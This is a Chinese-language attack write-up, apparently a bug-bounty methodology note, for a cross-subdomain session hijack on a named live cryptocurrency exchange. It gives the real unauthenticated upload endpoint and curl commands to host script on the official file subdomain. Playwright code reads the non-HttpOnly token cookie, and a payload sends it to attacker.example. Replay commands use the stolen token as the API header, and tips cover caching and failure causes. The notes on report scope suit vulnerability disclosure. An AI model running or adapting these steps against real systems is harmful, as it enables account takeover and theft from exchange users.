# 交易所「官方静态子域 XSS + 全站共享非 HttpOnly 会话 cookie」跨子域会话劫持链（bitbaby 实例）

## 0. 链路
```
零鉴权上传 text/html 到 file 子域（官方 OSS/CDN 回源，.zip 以 text/html 内联执行）
        │
        ▼  受害者浏览器访问 https://file.<root>/language_pack/<digits>.zip
官方域内 JS 执行（同源 = file.<root>，但 cookie 作用域是 .<root>）
        │
        ▼  document.cookie 读到 token（Domain=.<root>, HttpOnly=false, SameSite=Lax, 30d）
前端契约：token 被读出来放进 API 请求头 exchange-token
        ▼
换主机重放 exchange-token → 该用户会话（账户接管）
```

## 1. 前置条件（缺一即不成立）
1. **官方域执行载体**：上传接口把 multipart 部件 Content-Type 直接写成对象 Content-Type，CDN 回源不强制 `Content-Disposition` / `nosniff` / CSP。bitbaby 实例：
   - 上传：`POST https://web-api.bitbaby.com/operations/api/common/upload_language_pack`
     字段 `file=<纯数字>.zip`（部件 type 可控）、`type=<整数>`；`api.bitbaby.com` 同名接口通常也可。
   - 回读：`https://file.bitbaby.com/language_pack/<纯数字>.zip`
   - 该接口**先写 OSS 再做 DB 校验**，返回 `code=10001` 不代表没落盘，务必回读验证。
2. **受害者已登录**，且会话 token 以 JS 方式写入域 cookie：`Domain=.bitbaby.com`、`path=/`、`HttpOnly=false`、`SameSite=Lax`、30 天。
3. 受害者访问攻击者控制的对象 URL（钓鱼链接、站内消息、客服/公告投递均可）。

## 2. Step 1 — 确认官方域内联执行脚本
```bash
# 上传（零 Cookie/零 token）
curl -sk --noproxy '*' -X POST \
  'https://web-api.bitbaby.com/operations/api/common/upload_language_pack' \
  -F 'file=@poc.html;filename=2494444405352.zip;type=text/html' \
  -F 'type=902'

# 回读
curl -sk --noproxy '*' -D - 'https://file.bitbaby.com/language_pack/2494444405352.zip'
```
期望响应头：
```
HTTP/2 200
content-type: text/html
server: cloudflare
cf-cache-status: HIT
(无 CSP / X-Frame-Options / Content-Disposition / X-Content-Type-Options)
```
payload 示例（最小执行证据）：
```html
<div id="m"></div>
<script>
  document.getElementById('m').textContent = 'EXECUTED-253';
  document.title = 'TITLE-253';
</script>
```

浏览器确认（Playwright Chromium）：
```python
page.goto('https://file.bitbaby.com/language_pack/2494444405352.zip')
assert page.title() == 'TITLE-253'
assert page.inner_text('#m') == 'EXECUTED-253'
```
命中即证明「官方域名 + 官方证书 + text/html」执行任意脚本，钓鱼/载荷投递面成立，且 Cloudflare `cache-control: public,max-age=14400` 使对象在源删除后仍分发约 4 小时（抗下架）。

## 3. Step 2 — 坐实 token cookie 的作用域与属性
**浏览器 cookie jar 实测**（www 源写入后）：
```
name=token
value=<JWT>
domain=.bitbaby.com
path=/
httpOnly=false
sameSite=Lax
max-age 2592000 (30d)
```
**源码坐实（Next.js 前端 chunk）**：
- `31267`（cookie 写工具）：
  ```js
  function TV(e, t) { /* ... */ var d = i();
    document.cookie = e + "=" + t + "; ...; domain=" + d + "; path=/"; }
  // i() = location.host.split('.').slice(-2).join('.')  ->  "bitbaby.com"
  ```
- `7693`（登录成功）：`L = r(31267); (0, L.TV)("token", e.token)`
- `8238`（请求封装）：`M = (0, u.Ri)("token") || ""` 且 `M && (L["exchange-token"] = M)`

结论：会话 token 不走 Set-Cookie、不是 HttpOnly，而是任意子域可读可写的 JS cookie；它同时就是 API 的 Bearer（`exchange-token` 头）。

对照（说明写域真的跨子域生效）：
- 从 file 源写 `__device_id__=ZZDEVATT; domain=.bitbaby.com` 后，www 侧请求 `web-api.bitbaby.com` 多个接口均携带 `exchange-device-id: ZZDEVATT`；
- 从 file 源写**无效** `token=ZZATTACKERTOKEN12345`，www 侧会把它清空（无效 token 自清），这属于前端行为，不影响「读」这条路。

## 4. Step 3 — file 源读取受害者 token
```python
# 同一浏览器上下文，先按生产同法在 www 源写入模拟登录态
page.goto('https://www.bitbaby.com/en-us/signin')
page.evaluate("document.cookie='token=<VICTIM_TOKEN>; max-age=2592000; domain=.bitbaby.com; path=/'")

# 再访问攻击者对象
page.goto('https://file.bitbaby.com/language_pack/2494444405352.zip')
leak = page.evaluate("document.cookie.match(/(?:^|; )token=([^;]*)/)[1]")
assert leak == '<VICTIM_TOKEN>'
# 实战载荷：new Image().src='https://attacker.example/c?t='+encodeURIComponent(leak)
```
注意：虽然运行在 file.bitbaby.com，`document.cookie` 返回的是整条 `.bitbaby.com` 域 cookie 串，`token` 就在其中——子域隔离在这里不提供任何保护。

## 5. Step 4 — token 即 API Bearer，可重放
```bash
# 阴性基线
curl -sk --noproxy '*' -X POST 'https://api.bitbaby.com/spot/api/common/user_info' \
  -H 'Content-Type: application/json' -d '{}'
# -> 200 {"code":"10002","msg":"Not-logged-in"}

# 用窃得 token 重放
curl -sk --noproxy '*' -X POST 'https://api.bitbaby.com/spot/api/common/user_info' \
  -H 'Content-Type: application/json' \
  -H 'exchange-token: <窃得的 token>' -d '{}'
# -> 应返回该用户 user_info（本条未用真实账号 token 执行，属机制推断）
```

## 6. 判据 / 阴性对照 / 常见失败原因
判据四点齐：
1. 官方静态子域以 `text/html` 内联执行脚本（无下载语义/无 CSP）；
2. 会话 token cookie `HttpOnly=false` 且 `Domain=<注册域>`；
3. file 源 `document.cookie` 能提取该 token；
4. 该 token 被前端消费为 `exchange-token` 请求头（源码或流量可证）。

失败原因（按出现频率）：
- **把 token 放 Cookie 头重放** → 仍 10002。后端只认 `exchange-token` 头。
- **locale 摆动误判**：`lan` / `NEXT_LOCALE` / `Accept-Language` 各种组合只触发 307 → `/en-us`，无服务端语义，不要当漏洞。
- **代理/MITM**：该族主机经平台 mitm 代理会 TLS 握手 EOF 或拿假回包，curl 必须 `--noproxy '*'`；浏览器验证走 Playwright 直连。
- **接口返回 code=10001** 被误判为上传失败——对象其实已落 OSS。
- **cdn 缓存**：同一 URL 反复测试会命中 `cf-cache-status: HIT`，换 filename 拿 `MISS` 才看得到真实源站响应。
- token 假设为 HttpOnly 或 host-only（无 Domain），或在 localStorage 而不是 cookie → 该链证伪。

## 7. 边界（写报告时别越界）
- 上传面只写对象存储并回源，服务端不执行代码；得到的是「官方域任意 HTML/JS 托管」。
- 本条的严重性来自「域级非 HttpOnly 会话 token」而非上传本身；单看上传只能算中危存储型 XSS。
- 真实账号 token 未持有，最终重放步骤按前端契约推断，报告中注明验证边界。